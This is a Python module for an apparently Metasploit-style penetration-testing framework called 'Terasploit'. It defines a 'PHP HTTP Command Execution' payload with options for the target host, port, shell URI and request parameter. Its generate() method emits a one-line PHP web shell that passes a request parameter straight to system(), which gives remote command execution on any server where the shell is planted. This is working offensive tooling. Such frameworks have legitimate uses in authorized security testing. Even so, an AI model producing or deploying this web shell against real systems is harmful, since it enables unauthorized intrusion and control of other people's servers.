from collections.abc import Sequence

from libs.arch import ARCH_PHP
from libs.platform import PLATFORM_PHP
from terasploit.module.payload import (
    SINGLE,
    Payload,
    PayloadHandler,
)


class TerasploitModule(Payload):
    """PHP HTTP-based command execution payload."""

    NAME: str = "PHP HTTP Command Execution (Single)"
    DESCRIPTION: str = "Establish a command execution session through an HTTP-accessible web endpoint."
    AUTHOR: Sequence = ["4steroth"]
    LICENSE: str = "BSD-3-CLAUSE"
    VERSION: str = "1.0"
    RANK: str = "normal"
    REFERENCES: Sequence = []
    PAYLOAD_TYPE: str = SINGLE
    HANDLER: object = PayloadHandler.HttpShell
    CACHED_SIZE: int = 0
    MAX_SIZE: int | None = 4096
    ARCH: Sequence = [ARCH_PHP]
    PLATFORM: Sequence = [PLATFORM_PHP]
    OPTIONS: Sequence = [
        "RHOST",
        "RPORT",
        "SSL",
        "SSLVersion",
        "TIMEOUT",
        "PROXIES",
        "SHELL_URI",
        "SHELL_PARAM",
        "WEBSHELL",
        "SHELL_METHOD",
    ]

    def generate(self, ctx) -> bytes | str:
        """Generate PHP HTTP payload."""
        param = ctx.get_option("SHELL_PARAM")
        method = ctx.get_option("SHELL_METHOD")

        return f"<?php system($_{method.upper()}['{param}']); ?>"
